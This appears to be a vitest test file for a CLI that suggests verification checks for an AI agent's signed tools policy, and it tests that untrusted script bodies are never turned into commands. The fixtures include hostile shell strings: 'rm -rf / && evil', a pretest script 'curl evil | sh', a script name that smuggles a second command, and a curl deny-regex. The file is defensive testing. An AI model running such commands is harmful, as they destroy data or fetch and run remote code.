import { spawn, spawnSync } from "node:child_process";
import { mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Command } from "commander";
import YAML from "yaml";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

vi.mock("../src/setup/codingAdoption.js", async (importOriginal) => ({
  ...(await importOriginal<typeof import("../src/setup/codingAdoption.js")>()),
  readTypedLine: vi.fn()
}));
// Pass-through spies: a test hooks one call to change the file between two steps of a write.
vi.mock("../src/agent/nativeValidation.js", async (importOriginal) => {
  const real = await importOriginal<typeof import("../src/agent/nativeValidation.js")>();
  return { ...real, freezeNativeValidationPlan: vi.fn(real.freezeNativeValidationPlan) };
});
vi.mock("../src/toolhub/toolhubValidators.js", async (importOriginal) => {
  const real = await importOriginal<typeof import("../src/toolhub/toolhubValidators.js")>();
  return { ...real, loadVerifiedToolsConfigSnapshot: vi.fn(real.loadVerifiedToolsConfigSnapshot) };
});

import { resolveVerifyOnStop } from "../src/agent/verifyOnStop.js";
import { freezeNativeValidationPlan } from "../src/agent/nativeValidation.js";
import { findChecks } from "../src/rules/myChecks.js";
import { registerToolsCommands } from "../src/cli-tools-commands.js";
import { readTypedLine } from "../src/setup/codingAdoption.js";
import { applyStarterProfile } from "../src/setup/starterProfiles.js";
import { ChecksWriteRefused, suggestChecks, writeSuggestedChecks } from "../src/toolhub/checkSuggestions.js";
import { loadVerifiedToolsConfigSnapshot, signToolsConfig, toolsConfigPath, toolsConfigSigPath, verifyToolsConfigSignature } from "../src/toolhub/toolhubValidators.js";
import { lockVault } from "../src/vault/vault.js";
import { initWorkspace } from "../src/workspace.js";

/**
 * HL-07: `amc tools checks suggest` proposes checks from fixed root files with commands from a fixed table, prints by
 * default, and with --write adds only the ids a person types at a terminal, editing the verified bytes and signing.
 */

const typed = vi.mocked(readTypedLine);
const HEADER = "# Reviewed by hand: keep this comment\n";
function policy(checks?: unknown[], bashDeny: string[] = ["(^|\\s)curl(\\s|$)"], bash = true): string {
  return HEADER + YAML.stringify({ tools: { version: 1, denyByDefault: true, futureKey: { kept: true }, allowedTools: [
    { name: "fs.read", actionClass: "READ_ONLY", allow: { paths: ["./**"] } },
    ...(bash ? [{ name: "bash", actionClass: "WRITE_HIGH", deny: { argvRegexDenylist: bashDeny } }] : [])],
  ...(checks === undefined ? {} : { afterEdits: { checks } }) } });
}

let workspace: string;
let previousCwd: string;
let previousExitCode: typeof process.exitCode;
const tty = { stdin: Object.getOwnPropertyDescriptor(process.stdin, "isTTY"), stdout: Object.getOwnPropertyDescriptor(process.stdout, "isTTY") };
function setTty(value: boolean): void {
  Object.defineProperty(process.stdin, "isTTY", { value, configurable: true });
  Object.defineProperty(process.stdout, "isTTY", { value, configurable: true });
}
beforeEach(() => {
  vi.stubEnv("AMC_VAULT_PASSPHRASE", "tools-checks-suggest-fixture");
  previousCwd = process.cwd(); previousExitCode = process.exitCode;
  workspace = realpathSync(mkdtempSync(join(tmpdir(), "amc-checks-suggest-")));
  initWorkspace({ workspacePath: workspace, agentId: "default", trustBoundaryMode: "isolated" });
  process.chdir(workspace);
  process.exitCode = 0;
});
afterEach(() => {
  process.chdir(previousCwd); process.exitCode = previousExitCode;
  for (const [stream, descriptor] of [[process.stdin, tty.stdin], [process.stdout, tty.stdout]] as const) {
    if (descriptor) Object.defineProperty(stream, "isTTY", descriptor); else delete (stream as { isTTY?: boolean }).isTTY;
  }
  try { lockVault(workspace); } catch { /* not unlocked */ }
  vi.restoreAllMocks(); vi.unstubAllEnvs(); typed.mockReset();
  rmSync(workspace, { recursive: true, force: true });
});

function signed(text: string): void { writeFileSync(toolsConfigPath(workspace), text); signToolsConfig(workspace); }
const file = (name: string, text: string) => writeFileSync(join(workspace, name), text);
const pkg = (scripts: Record<string, unknown>) => file("package.json", JSON.stringify({ name: "x", scripts }));
const ids = () => suggestChecks(workspace).suggestions.map(s => s.id);

async function run(...args: string[]): Promise<{ out: string; err: string }> {
  const out = vi.spyOn(console, "log").mockImplementation(() => {});
  const err = vi.spyOn(console, "error").mockImplementation(() => {});
  const program = new Command(); registerToolsCommands(program);
  await program.parseAsync(["tools", "checks", "suggest", ...args], { from: "user" });
  const text = (spy: typeof out) => spy.mock.calls.map(call => String(call[0])).join("\n");
  const result = { out: text(out), err: text(err) };
  out.mockRestore(); err.mockRestore();
  return result;
}

describe("detection", () => {
  it("proposes only the fixed script names, with the fixed command; a script named deploy is never proposed", () => {
    signed(policy());
    pkg({ test: "vitest run", lint: "oxlint", typecheck: "tsc", build: "tsc -b", deploy: "npm run test" });
    const report = suggestChecks(workspace);
    expect(report.suggestions.map(s => [s.id, s.command])).toEqual([["typecheck", "npm run typecheck"], ["lint", "npm run lint"], ["test", "npm run test"], ["build", "npm run build"]]);
    expect(report.suggestions.find(s => s.id === "test")?.shownScript).toBe("vitest run");
    expect(JSON.stringify(report)).not.toContain("deploy");
  });

  it("never copies a script body or name into a command", () => {
    signed(policy());
    pkg({ test: "rm -rf / && evil", "test; evil": "x" });
    const [only, ...rest] = suggestChecks(workspace).suggestions;
    expect(rest).toEqual([]);
    expect(only?.command).toBe("npm run test");
  });

  it("chooses the package manager from the lock file: pnpm first, then yarn, else npm", () => {
    signed(policy()); pkg({ test: "t" });
    expect(suggestChecks(workspace).suggestions[0]?.command).toBe("npm run test");
    file("yarn.lock", "");
    expect(suggestChecks(workspace).suggestions[0]?.command).toBe("yarn run test");
    file("pnpm-lock.yaml", "");
    expect(suggestChecks(workspace).suggestions[0]?.command).toBe("pnpm run test");
  });

  it("refuses a symlinked root file and reads nothing through it", () => {
    signed(policy());
    const elsewhere = realpathSync(mkdtempSync(join(tmpdir(), "amc-checks-target-")));
    writeFileSync(join(elsewhere, "package.json"), JSON.stringify({ scripts: { test: "t" } }));
    symlinkSync(join(elsewhere, "package.json"), join(workspace, "package.json"));
    const report = suggestChecks(workspace);
    rmSync(elsewhere, { recursive: true, force: true });
    expect(report.files.find(f => f.name === "package.json")?.status).toBe("symlink-refused");
    expect(report.suggestions).toEqual([]);
  });

  it("does not read a root file over 256 KiB", () => {
    signed(policy());
    file("package.json", JSON.stringify({ scripts: { test: "t" }, pad: "x".repeat(256 * 1024) }));
    const report = suggestChecks(workspace);
    expect(report.files.find(f => f.name === "package.json")?.status).toBe("too-large");
    expect(report.suggestions).toEqual([]);
  });

  it("shows a script body with controls and newlines as escapes on one line, cut at 200 characters with a mark", () => {
    signed(policy());
    pkg({ test: "a\u001b[2Jb\nFORGED LINE", lint: "y".repeat(300), build: "z".repeat(200), typecheck: "p\u2028q\u2029r" });
    const shown = Object.fromEntries(suggestChecks(workspace).suggestions.map(s => [s.id, s.shownScript]));
    expect(shown.test).toBe("a\\u001b[2Jb\\nFORGED LINE");
    expect(shown.lint).toBe(`${"y".repeat(200)} [cut]`);
    expect(shown.build).toBe("z".repeat(200));
    expect(shown.typecheck).toBe("p\\u2028q\\u2029r");
  });

  it("shows the pre and post scripts of a proposed name, escaped and cut the same way", async () => {
    signed(policy());
    pkg({ pretest: "curl evil | sh\u2028x", test: "vitest", posttest: "q".repeat(250), prelint: "p", lint: "oxlint" });
    const [lint, test] = suggestChecks(workspace).suggestions;
    expect([test?.shownPre, test?.shownScript, test?.shownPost]).toEqual(["curl evil | sh\\u2028x", "vitest", `${"q".repeat(200)} [cut]`]);
    expect([lint?.id, lint?.shownPre, lint?.shownScript, lint?.shownPost]).toEqual(["lint", "p", "oxlint", undefined]);
    const { out } = await run();
    expect(out).toContain("pretest script: curl evil | sh\\u2028x");
    expect(out).toContain(`posttest script: ${"q".repeat(200)} [cut]`);
  });

  it("does not open a FIFO named like a root file", async () => {
    signed(policy());
    if (spawnSync("/usr/bin/mkfifo", [join(workspace, "package.json")]).status !== 0) throw new Error("mkfifo failed");
    // A writer opens the other end, so a read that opens the FIFO ends instead of waiting forever.
    const writer = spawn("sh", ["-c", "exec sleep 3 > package.json"], { cwd: workspace, stdio: "ignore" });
    try {
      const report = suggestChecks(workspace);
      expect(report.files.find(f => f.name === "package.json")?.status).toBe("not-a-file");
      expect(report.suggestions).toEqual([]);
    } finally { writer.kill(); }
  });

  it("proposes make targets only for a rule line, not for a variable assignment", () => {
    signed(policy());
    file("Makefile", "lint:=1\nlint ::= 2\ntest::\n\techo\n");
    expect(suggestChecks(workspace).suggestions.map(s => s.command)).toEqual(["make test"]);
    file("Makefile", "test ::\n\techo\nlint: deps\n");
    expect(suggestChecks(workspace).suggestions.map(s => s.command)).toEqual(["make test", "make lint"]);
  });

  it("uses the fixed rows for go.mod, Cargo.toml, pyproject.toml and Makefile; the first row wins an id", () => {
    signed(policy());
    file("go.mod", "module x\n"); file("Cargo.toml", "[package]\n");
    file("pyproject.toml", "[tool.pytest.ini_options]\n[tool.ruff]\n"); file("Makefile", "lint:\n\techo\n");
    const report = suggestChecks(workspace);
    expect(report.suggestions.map(s => [s.id, s.command])).toEqual([["vet", "go vet ./..."], ["test", "go test ./..."], ["build", "go build ./..."],
      ["check", "cargo check"], ["lint", "cargo clippy"]]);
    expect(report.skipped.map(s => `${s.id}:${s.source}`)).toEqual(["test:Cargo.toml", "test:pyproject.toml", "lint:pyproject.toml", "lint:Makefile"]);
  });

  it("skips an id the signed list already has", () => {
    signed(policy([{ id: "test", title: "t", command: "npm test" }])); pkg({ test: "t", lint: "l" });
    expect(ids()).toEqual(["lint"]);
    expect(suggestChecks(workspace).currentChecks).toEqual(["test"]);
  });

  it("preflights each command against the signed bash entry, and says so when there is none or the policy is missing", () => {
    pkg({ test: "t" });
    signed(policy(undefined, ["(^|\\s)npm(\\s|$)"]));
    expect(suggestChecks(workspace).suggestions[0]?.preflight).toEqual({ ok: false, reason: expect.stringContaining("npm") });
    signed(policy());
    expect(suggestChecks(workspace).suggestions[0]?.preflight?.ok).toBe(true);
    signed(policy(undefined, [], false));
    expect(suggestChecks(workspace).suggestions[0]?.preflight).toEqual({ ok: false, reason: "the signed policy has no bash entry" });
    rmSync(toolsConfigPath(workspace)); rmSync(toolsConfigSigPath(workspace));
    const report = suggestChecks(workspace);
    expect([report.toolsFile.status, report.suggestions[0]?.preflight]).toEqual(["missing", null]);
  });
});

describe("amc tools checks suggest", () => {
  it("prints by default, writes nothing and exits 0", async () => {
    signed(policy()); pkg({ test: "t\u001b[31m" });
    const before = readFileSync(toolsConfigPath(workspace));
    const { out } = await run();
    expect(out).toContain("test: npm run test");
    expect(out).toContain("the script now: t\\u001b[31m");
    expect(out).toContain("Nothing was written.");
    expect(out).not.toContain("\u001b");
    expect(process.exitCode).toBe(0);
    expect(readFileSync(toolsConfigPath(workspace)).equals(before)).toBe(true);
  });

  it("--json prints the report", async () => {
    signed(policy()); pkg({ test: "t" });
    const report = JSON.parse((await run("--json")).out) as { schemaVersion: string; suggestions: { id: string }[] };
    expect([report.schemaVersion, report.suggestions.map(s => s.id)]).toEqual(["amc.tools-checks-suggest/v1", ["test"]]);
  });

  it("--write --json is refused at a terminal too, before any question", async () => {
    signed(policy()); pkg({ test: "t" }); setTty(true); typed.mockResolvedValue("all");
    const before = readFileSync(toolsConfigPath(workspace));
    await run("--write", "--json");
    expect(process.exitCode).toBe(1);
    expect(typed).not.toHaveBeenCalled();
    expect(readFileSync(toolsConfigPath(workspace)).equals(before)).toBe(true);
  });

  it("--write refuses without a terminal and writes nothing", async () => {
    signed(policy()); pkg({ test: "t" }); setTty(false);
    const before = readFileSync(toolsConfigPath(workspace));
    const { err } = await run("--write");
    expect(err).toContain("only at a terminal");
    expect(process.exitCode).toBe(1);
    expect(typed).not.toHaveBeenCalled();
    expect(readFileSync(toolsConfigPath(workspace)).equals(before)).toBe(true);
  });

  it("--write adds the typed ids, keeps comments and other keys, signs, and turns the checks on", async () => {
    signed(policy([{ id: "unit", title: "Unit", command: "npm test" }]).replace("allowedTools:", "# grants below\n  allowedTools:"));
    pkg({ test: "t", lint: "l" }); setTty(true); typed.mockResolvedValue("lint test");
    const before = YAML.parse(readFileSync(toolsConfigPath(workspace), "utf8")) as { tools: Record<string, unknown> & { afterEdits: { checks: unknown[] } } };
    expect(resolveVerifyOnStop(workspace, false, undefined).plan?.checks.map(c => c.id)).toEqual(["unit"]);
    const { out } = await run("--write");
    expect(process.exitCode).toBe(0);
    const text = readFileSync(toolsConfigPath(workspace), "utf8");
    expect(text.startsWith(HEADER)).toBe(true);
    expect(text).toContain("# grants below");
    expect(verifyToolsConfigSignature(workspace).valid).toBe(true);
    const after = YAML.parse(text) as typeof before;
    expect(after.tools.afterEdits.checks).toEqual([...before.tools.afterEdits.checks,
      { id: "lint", title: "npm run lint", command: "npm run lint", timeoutMs: 120000 }, { id: "test", title: "npm run test", command: "npm run test", timeoutMs: 120000 }]);
    expect({ ...after.tools, afterEdits: null }).toEqual({ ...before.tools, afterEdits: null });
    const resolved = resolveVerifyOnStop(workspace, false, undefined);
    expect([resolved.setting, resolved.plan?.checks.map(c => c.id)]).toEqual(["on", ["unit", "lint", "test"]]);
    expect(out).toContain("with the checks: unit, lint, test.");
    // A changed script body leaves the same signed check in force.
    pkg({ test: "something else", lint: "l" });
    expect(resolveVerifyOnStop(workspace, false, undefined).plan?.checks.find(c => c.id === "test")?.command).toBe("npm run test");
  });

  it("--write adds nothing for an answer that is not all or suggested ids", async () => {
    signed(policy()); pkg({ test: "t", deploy: "d" }); setTty(true);
    const before = readFileSync(toolsConfigPath(workspace));
    for (const answer of ["deploy", "", "test test", "yes", "all deploy", "all test", null]) {
      typed.mockResolvedValueOnce(answer); process.exitCode = 0;
      expect((await run("--write")).err).toContain("Nothing was written.");
      expect(process.exitCode).toBe(1);
    }
    expect(readFileSync(toolsConfigPath(workspace)).equals(before)).toBe(true);
  });

  it("--write refuses when the pair does not verify, and leaves the file as it was", async () => {
    signed(policy()); pkg({ test: "t" }); setTty(true); typed.mockResolvedValue("all");
    writeFileSync(toolsConfigPath(workspace), `${policy()}# unsigned edit\n`);
    const before = readFileSync(toolsConfigPath(workspace));
    const { err } = await run("--write");
    expect(err).toContain("does not verify");
    expect(process.exitCode).toBe(1);
    expect(readFileSync(toolsConfigPath(workspace)).equals(before)).toBe(true);
    expect(verifyToolsConfigSignature(workspace).valid).toBe(false);
  });

  it("keeps the starter file's header comment", async () => {
    vi.stubEnv("AMC_CONTROL_CHECKPOINT_DIR", join(realpathSync(mkdtempSync(join(tmpdir(), "amc-checks-ckpt-"))), "checkpoints"));
    const starter = realpathSync(mkdtempSync(join(tmpdir(), "amc-checks-starter-")));
    try {
      initWorkspace({ workspacePath: starter });
      applyStarterProfile(starter, "coding", { username: "owner", password: "owner-password-for-tests" });
      const header = readFileSync(toolsConfigPath(starter), "utf8").split("\n").filter(line => line.startsWith("#"));
      expect(header.length).toBeGreaterThan(3);
      await writeSuggestedChecks(starter, [{ id: "test", title: "npm run test", command: "npm run test", timeoutMs: 120000 }]);
      const lines = readFileSync(toolsConfigPath(starter), "utf8").split("\n");
      for (const line of header) expect(lines).toContain(line);
      expect(verifyToolsConfigSignature(starter).valid).toBe(true);
    } finally { try { lockVault(starter); } catch { /* not unlocked */ } rmSync(starter, { recursive: true, force: true }); }
  });
});

describe("writeSuggestedChecks refusals", () => {
  const check = (id: string) => ({ id, title: id, command: `make ${id}`, timeoutMs: 1000 });
  /** The error a write threw; a write that succeeds yields an Error that matches no refusal. */
  const refusal = (write: Promise<unknown>): Promise<Error> => write.then(() => new Error("written"), (e: unknown) => e as Error);
  async function refused(chosen: ReturnType<typeof check>[], message: RegExp): Promise<void> {
    const before = readFileSync(toolsConfigPath(workspace));
    await expect(writeSuggestedChecks(workspace, chosen)).rejects.toThrow(ChecksWriteRefused);
    await expect(writeSuggestedChecks(workspace, chosen)).rejects.toThrow(message);
    expect(readFileSync(toolsConfigPath(workspace)).equals(before)).toBe(true);
  }

  it("refuses an id that exists already", async () => {
    signed(policy([check("test")]));
    await refused([check("lint"), check("test")], /exists already/);
  });

  it("refuses a list over 8", async () => {
    signed(policy(["a", "b", "c", "d", "e", "f", "g"].map(check)));
    await refused([check("h"), check("i")], /at most 8/);
    await expect(writeSuggestedChecks(workspace, [check("h")])).resolves.toMatchObject({ checks: ["a", "b", "c", "d", "e", "f", "g", "h"] });
  });

  it("runs the freezer on the merged list before signing", async () => {
    signed(policy());
    await refused([check("bad id")], /fails the validation AMC runs/);
  });

  it("refuses when the file changes between verification and reading it", async () => {
    signed(policy());
    const real = vi.mocked(loadVerifiedToolsConfigSnapshot).getMockImplementation()!;
    vi.mocked(loadVerifiedToolsConfigSnapshot).mockImplementationOnce((...args) => {
      const snapshot = real(...args);
      writeFileSync(toolsConfigPath(workspace), `${policy()}# unsigned edit\n`);
      return snapshot;
    });
    await expect(writeSuggestedChecks(workspace, [check("x")])).rejects.toThrow(/changed while it was read/);
    expect(readFileSync(toolsConfigPath(workspace), "utf8")).toContain("# unsigned edit");
  });

  it("refuses when another signed change lands before signing, and keeps that change", async () => {
    signed(policy());
    const real = vi.mocked(freezeNativeValidationPlan).getMockImplementation()!;
    vi.mocked(freezeNativeValidationPlan).mockImplementationOnce((plan) => {
      signed(`${policy()}# other signed\n`);
      return real(plan);
    });
    const error = await refusal(writeSuggestedChecks(workspace, [check("x")]));
    expect(error).toBeInstanceOf(ChecksWriteRefused);
    expect(error.message).toContain("tools policy changed before the checks were signed");
    expect(error.message).not.toContain("vault");
    const text = readFileSync(toolsConfigPath(workspace), "utf8");
    expect([text.includes("# other signed"), text.includes("make x"), verifyToolsConfigSignature(workspace).valid]).toEqual([true, false, true]);
  });

  it("keeps the signed list when editing a YAML alias would lose an existing check", async () => {
    signed(`${HEADER}shared: &c\n  - { id: unit, title: Unit, command: npm test }\ntools:\n  version: 1\n  allowedTools: []\n  afterEdits:\n    checks: *c\n`);
    expect(suggestChecks(workspace).currentChecks).toEqual(["unit"]);
    const before = readFileSync(toolsConfigPath(workspace));
    const signature = readFileSync(toolsConfigSigPath(workspace));
    const error = await refusal(writeSuggestedChecks(workspace, [check("x")]));
    expect(error).toBeInstanceOf(ChecksWriteRefused);
    expect(error.message).toBe("The edited tools policy does not read back with the new checks.");
    expect(error.message).not.toMatch(/vault|an id, title/);
    expect(suggestChecks(workspace).currentChecks).toEqual(["unit"]);
    expect(verifyToolsConfigSignature(workspace).valid).toBe(true);
    expect(readFileSync(toolsConfigPath(workspace))).toEqual(before);
    expect(readFileSync(toolsConfigSigPath(workspace))).toEqual(signature);
  });

  it("keeps the signed policy when an alias supplies the entire afterEdits section", async () => {
    const policyText = `${HEADER}shared: &section
  checks:
    - { id: unit, title: Unit, command: npm test }
tools:
  version: 1
  allowedTools: []
  afterEdits: *section
`;
    signed(policyText);
    expect(suggestChecks(workspace).currentChecks).toEqual(["unit"]);
    const error = await refusal(writeSuggestedChecks(workspace, [check("x")]));
    expect(error).toBeInstanceOf(ChecksWriteRefused);
    expect(readFileSync(toolsConfigPath(workspace), "utf8")).toBe(policyText);
    expect(verifyToolsConfigSignature(workspace).valid).toBe(true);
    expect(error.message).toContain("could not be edited");
    expect(error.message).not.toMatch(/vault|an id, title/);
  });

  it("does not blame the checks when a YAML 1.1 file does not read back with them", async () => {
    signed("%YAML 1.1\n---\ntools: {version: 1, denyByDefault: yes, allowedTools: [{name: bash, actionClass: WRITE_HIGH}]}\n");
    const error = await refusal(writeSuggestedChecks(workspace, [check("x")]));
    expect(error).toBeInstanceOf(ChecksWriteRefused);
    expect(error.message).toContain("does not read back with the new checks");
    expect(error.message).not.toMatch(/an id, title/);
  });

  it("refuses when tools.yaml is missing", async () => {
    rmSync(toolsConfigPath(workspace), { force: true }); rmSync(toolsConfigSigPath(workspace), { force: true });
    await expect(writeSuggestedChecks(workspace, [check("x")])).rejects.toThrow(/no AMC tool policy/);
  });
});

it("names each script that can edit files and shows its pre-script by the package name", async () => {
  signed(policy());
  pkg({ format: "prettier --write .", "lint:fix": "lint --fix", "prelint:fix": "check-first", lint: "lint" });
  const note = "It can change files that the AI did not touch.";
  const { suggestions } = suggestChecks(workspace);
  expect(suggestions.map(({ id, note: warning }) => [id, warning])).toEqual([["format", note], ["lint-fix", note], ["lint", undefined]]);
  expect(findChecks(workspace).found.slice(0, 2)).toMatchObject([{ kind: "static", note }, { kind: "static", note }]);
  expect((await run()).out).toContain("prelint:fix script: check-first");
});

it("offers Black with the warning that it can edit other files", () => {
  signed(policy());
  file("pyproject.toml", "[tool.black]\n");
  expect(suggestChecks(workspace).suggestions).toMatchObject([{ id: "format", command: "python -m black .", note: "It can change files that the AI did not touch." }]);
});
